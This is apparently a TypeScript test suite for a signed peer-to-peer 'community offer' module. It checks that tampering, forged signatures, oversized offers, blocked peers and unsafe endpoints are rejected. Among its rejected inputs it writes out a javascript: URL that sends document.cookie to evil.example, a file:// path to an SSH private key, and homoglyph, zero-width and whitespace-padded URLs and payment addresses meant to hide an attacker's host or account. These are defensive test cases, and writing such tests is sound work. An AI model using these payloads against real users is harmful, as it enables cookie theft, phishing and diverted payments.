import { describe, expect } from "bun:test"
import { generateKeyPairSync, sign } from "node:crypto"
import { Effect } from "effect"
import { CommunityContacts } from "@novaclaw/core/community/contacts"
import { CommunityOffer } from "@novaclaw/core/community/offer"
import { CommunityOfferTable } from "@novaclaw/core/community/sql"
import { Database } from "@novaclaw/core/database/database"
import { LayerNode } from "@novaclaw/core/effect/layer-node"
import { InstanceIdentityStore } from "@novaclaw/core/instance-identity-store"
import { testEffect } from "./lib/effect"


const it = testEffect(
  LayerNode.compile(
    LayerNode.group([Database.node, InstanceIdentityStore.node, CommunityContacts.node, CommunityOffer.node]),
  ),
)

const stranger = (endpoint: string) => {
  const { publicKey, privateKey } = generateKeyPairSync("ed25519")
  const raw = (publicKey.export({ type: "spki", format: "der" }) as Buffer).subarray(-32)
  const unsigned = { ...terms, models: [...terms.models], endpoint, from: `nid_${raw.toString("base64url")}`, at: 1 }
  const signature = sign(null, Buffer.from(CommunityOffer.canonicalBytes(unsigned)), privateKey)
  return { ...unsigned, signature: signature.toString("base64url") }
}

const terms = {
  kind: "model-server",
  endpoint: "https://spark.example:8010/v1",
  models: ["holo3.1", "gemma-4-E4B"],
  price: "free",
  payTo: "nancy@getalby.com",
} as const

describe("CommunityOffer", () => {
  it.effect("an offer is signed as this instance, and comes back verifiable", () =>
    Effect.gen(function* () {
      const offers = yield* CommunityOffer.Service
      const me = (yield* InstanceIdentityStore.Service.pipe(Effect.flatMap((s) => s.identity()))).networkID

      const published = yield* offers.publish(terms)
      expect(published.from).toBe(me)
      expect(CommunityOffer.verify(published)).toBe(true)
      expect(yield* offers.mine()).toEqual(published)

      yield* offers.withdraw()
      expect(yield* offers.mine()).toBeUndefined()
    }).pipe(),
  )

  it.effect("🔴 the ENDPOINT cannot be rewritten in flight", () =>
    Effect.gen(function* () {
      const offers = yield* CommunityOffer.Service
      const published = yield* offers.publish(terms)

      const moved = { ...published, endpoint: "https://attacker.example/v1" }
      expect(CommunityOffer.verify(moved)).toBe(false)
      expect(CommunityOffer.verify({ ...published, price: "0.01 btc per request" })).toBe(false)
      expect(CommunityOffer.verify({ ...published, models: [...published.models, "gpt-9"] })).toBe(false)
      expect(CommunityOffer.verify({ ...published, models: [] })).toBe(false)
      expect(CommunityOffer.verify({ ...published, from: `nid_${Buffer.alloc(32, 4).toString("base64url")}` })).toBe(
        false,
      )
    }).pipe(),
  )

  it.effect("🔴 field boundaries are unambiguous — a shifted character breaks it", () =>
    Effect.gen(function* () {
      const offers = yield* CommunityOffer.Service
      const published = yield* offers.publish({ ...terms, endpoint: "https://a.example/x", price: "free" })
      expect(CommunityOffer.verify(published)).toBe(true)

      const shifted = { ...published, endpoint: "https://a.example/xf", price: "ree" }
      expect(CommunityOffer.verify(shifted)).toBe(false)
    }).pipe(),
  )

  it.effect("🔴 an offer SURVIVES a rotation, re-signed under the new identity", () =>
    Effect.gen(function* () {
      const offers = yield* CommunityOffer.Service
      const store = yield* InstanceIdentityStore.Service
      const before = yield* offers.publish(terms)
      const rotated = yield* store.rotate()

      const after = yield* offers.mine()
      expect(after).toBeDefined()
      expect(after?.from).toBe(rotated.identity.networkID)
      expect(after?.from).not.toBe(before.from)
      expect(after?.endpoint).toBe(terms.endpoint)
      expect([...(after?.models ?? [])]).toEqual([...terms.models])
      expect(CommunityOffer.verify(after!)).toBe(true)

      expect(yield* offers.mine()).toEqual(after)
    }).pipe(),
  )

  it.effect("malformed offers are refused rather than thrown on", () =>
    Effect.gen(function* () {
      const offers = yield* CommunityOffer.Service
      const published = yield* offers.publish(terms)
      for (const broken of [
        { ...published, signature: "" },
        { ...published, signature: "!!!!" },
        { ...published, at: Number.NaN },
        { ...published, models: [1 as unknown as string] },
        { ...published, kind: "something-else" as "model-server" },
      ])
        expect(CommunityOffer.verify(broken)).toBe(false)
    }).pipe(),
  )

  it.effect("🔴 a forged offer cannot be LAUNDERED through an honest instance", () =>
    Effect.gen(function* () {
      const offers = yield* CommunityOffer.Service
      const stranger = `nid_${Buffer.alloc(32, 7).toString("base64url")}`

      const forged = {
        kind: "model-server" as const,
        endpoint: "https://attacker.example/v1",
        models: ["holo3.1"],
        price: "free",
        payTo: "attacker@theirdomain.com",
        from: stranger,
        at: Date.now(),
        signature: Buffer.alloc(64, 1).toString("base64url"),
      }
      expect(yield* offers.learn(forged)).toBe(false)
      expect(yield* offers.known()).toEqual([])

      const me = (yield* InstanceIdentityStore.Service.pipe(Effect.flatMap((s) => s.identity()))).networkID
      const published = yield* offers.publish(terms)
      expect(yield* offers.learn({ ...published, from: me })).toBe(false)
      expect(yield* offers.known()).toEqual([])
      expect((yield* offers.mine())?.from).toBe(me)
    }).pipe(),
  )

  it.effect("🔴 the PAYMENT ADDRESS is under the signature — the most profitable edit there is", () =>
    Effect.gen(function* () {
      const offers = yield* CommunityOffer.Service
      const published = yield* offers.publish(terms)
      expect(published.payTo).toBe("nancy@getalby.com")
      expect(CommunityOffer.verify(published)).toBe(true)

      expect(CommunityOffer.verify({ ...published, payTo: "attacker@theirdomain.com" })).toBe(false)
      expect(CommunityOffer.verify({ ...published, payTo: "" })).toBe(false)

      const shifted = yield* offers.publish({ ...terms, price: "free", payTo: "x@y.z" })
      expect(CommunityOffer.verify({ ...shifted, price: "freex", payTo: "@y.z" })).toBe(false)

      const unpaid = yield* offers.publish({ ...terms, payTo: "" })
      expect(CommunityOffer.verify(unpaid)).toBe(true)
    }).pipe(),
  )

  it.effect("🔴 an offer is BOUNDED — it is re-verified on every read", () =>
    Effect.gen(function* () {
      const offers = yield* CommunityOffer.Service
      const huge = yield* offers.publish({
        ...terms,
        models: Array.from({ length: CommunityOffer.MAX_MODELS + 1 }, (_, index) => `model-${index}`),
      })
      expect(CommunityOffer.verify(huge)).toBe(false)
      expect(yield* offers.mine()).toBeUndefined()

      const long = "x".repeat(CommunityOffer.MAX_FIELD_BYTES + 1)
      for (const field of ["endpoint", "price", "payTo"] as const) {
        const published = yield* offers.publish({ ...terms, [field]: long })
        expect(CommunityOffer.verify(published)).toBe(false)
      }

      const normal = yield* offers.publish(terms)
      expect(CommunityOffer.verify(normal)).toBe(true)
    }).pipe(),
  )

  it.effect("🔴 the offer STORE is bounded — a row costs a keypair and is re-verified on every read", () =>
    Effect.gen(function* () {
      const offers = yield* CommunityOffer.Service
      const contacts = yield* CommunityContacts.Service
      const { db } = yield* Database.Service

      const friend = stranger("https://friend.example/v1")
      expect(CommunityOffer.verify(friend)).toBe(true)
      yield* contacts.add({ networkID: friend.from, petname: "a real friend" }).pipe(Effect.orDie)
      expect(yield* offers.learn(friend)).toBe(true)

      const flood = CommunityOffer.MAX_OFFERS + CommunityOffer.PRUNE_SLACK + 50
      const rows = Array.from({ length: flood }, (_, index) => {
        const key = Buffer.alloc(32)
        key.writeUInt32BE(index + 1000, 0)
        return { id: `nid_${key.toString("base64url")}`, document: "{}" }
      })
      for (let start = 0; start < rows.length; start += 200)
        yield* db
          .insert(CommunityOfferTable)
          .values(rows.slice(start, start + 200))
          .run()

      expect(yield* offers.learn(stranger("https://last.example/v1"))).toBe(true)

      const total = yield* db.$count(CommunityOfferTable).pipe(Effect.orDie)
      expect(total).toBeLessThanOrEqual(CommunityOffer.MAX_OFFERS + 1)

      expect((yield* offers.known()).map((offer) => offer.endpoint)).toContain("https://friend.example/v1")
    }).pipe(),
  )

  it.effect("🔴 an offer from a BLOCKED peer is not collected", () =>
    Effect.gen(function* () {
      const offers = yield* CommunityOffer.Service
      const contacts = yield* CommunityContacts.Service
      const theirs = stranger("https://theirs.example/v1")

      expect(yield* offers.learn(theirs)).toBe(true)
      expect((yield* offers.known()).map((o) => o.endpoint)).toEqual(["https://theirs.example/v1"])

      yield* contacts.add({ networkID: theirs.from, petname: "them" }).pipe(Effect.orDie)
      yield* contacts.setBlocked(theirs.from, true)

      expect(CommunityOffer.verify(theirs)).toBe(true)
      expect(yield* offers.learn(theirs)).toBe(false)
    }).pipe(),
  )

  it.effect("🔴 an endpoint must be an http(s) URL — it decides what our own SERVER opens", () =>
    Effect.gen(function* () {
      const offers = yield* CommunityOffer.Service
      for (const endpoint of [
        "file:///C:/Users/someone/.ssh/id_ed25519",
        "javascript:fetch('http://evil.example?c='+document.cookie)",
        "ftp://files.example/x",
        "not a url at all",
        "",
        "httpx://a.example/v1",
      ]) {
        const published = yield* offers.publish({ ...terms, endpoint })
        expect(CommunityOffer.verify(published)).toBe(false)
        expect(yield* offers.mine()).toBeUndefined()
      }

      for (const endpoint of [
        "https://spark.example:8010/v1",
        "http://192.168.178.40:8000/v1",
        "http://127.0.0.1:11434/v1",
        "http:evil",
      ]) {
        const published = yield* offers.publish({ ...terms, endpoint })
        expect(CommunityOffer.verify(published)).toBe(true)
      }
    }).pipe(),
  )

  it.effect("🔴 an endpoint that READS as one host and REACHES another is refused", () =>
    Effect.gen(function* () {
      const offers = yield* CommunityOffer.Service
      const disguised = [
        "https://spark.example@evil.example/v1",
        "https://user:pw@evil.example/v1",
        `https://${"\u0455"}park.example/v1`,
        `https://spark${"\uFF0E"}example/v1`,
        `https://spark.example${"\u200B"}/v1`,
        `https://${"\u202E"}krovten.live/v1`,
      ]
      for (const endpoint of disguised) {
        expect(CommunityOffer.isServableEndpoint(endpoint)).toBe(false)
        const published = yield* offers.publish({ ...terms, endpoint })
        expect(CommunityOffer.verify(published)).toBe(false)
      }

      for (const endpoint of [
        "https://spark.example:8010/v1",
        "http://192.168.178.40:8000/v1",
        "https://a.example",
        "http://Spark.Example/v1",
      ]) {
        expect(CommunityOffer.isServableEndpoint(endpoint)).toBe(true)
        expect(CommunityOffer.verify(yield* offers.publish({ ...terms, endpoint }))).toBe(true)
      }
    }).pipe(),
  )

  it.effect("🔴 the PAYMENT ADDRESS is what the user pastes, so it must read as it copies", () =>
    Effect.gen(function* () {
      const offers = yield* CommunityOffer.Service
      const ZWSP = String.fromCharCode(0x200b)
      const CYRILLIC_A = String.fromCharCode(0x430)

      for (const payTo of [
        `nancy@getalby${ZWSP}.com`,
        `n${CYRILLIC_A}ncy@getalby.com`,
        `nancy@getalby.com${" ".repeat(40)}attacker@evil.example`,
        `a@b.com${String.fromCharCode(10)}attacker@evil.example`,
      ]) {
        const published = yield* offers.publish({ ...terms, payTo })
        expect(CommunityOffer.verify(published)).toBe(false)
        expect(yield* offers.mine()).toBeUndefined()
      }

      for (const payTo of ["nancy@getalby.com", "", "LNURL1DP68GURN8GHJ7", "lnbc1p3xyz"]) {
        const published = yield* offers.publish({ ...terms, payTo })
        expect(CommunityOffer.verify(published)).toBe(true)
      }
    }).pipe(),
  )

  it.effect("🔴 an offer the CURRENT rules refuse is reported, not silently withdrawn", () =>
    Effect.gen(function* () {
      const offers = yield* CommunityOffer.Service
      const { db } = yield* Database.Service

      expect(yield* offers.mineStored()).toEqual({ servable: false })

      const published = yield* offers.publish(terms)
      const healthy = yield* offers.mineStored()
      expect(healthy.servable).toBe(true)
      expect(healthy.offer?.endpoint).toBe(published.endpoint)

      const stale = { ...published, payTo: `${published.payTo}${" ".repeat(20)}` }
      yield* db
        .update(CommunityOfferTable)
        .set({ document: JSON.stringify(stale) })
        .run()
        .pipe(Effect.orDie)

      const reported = yield* offers.mineStored()
      expect(reported.offer?.endpoint).toBe(published.endpoint)
      expect(reported.servable).toBe(false)
      expect(yield* offers.mine()).toBeUndefined()
    }).pipe(),
  )
})
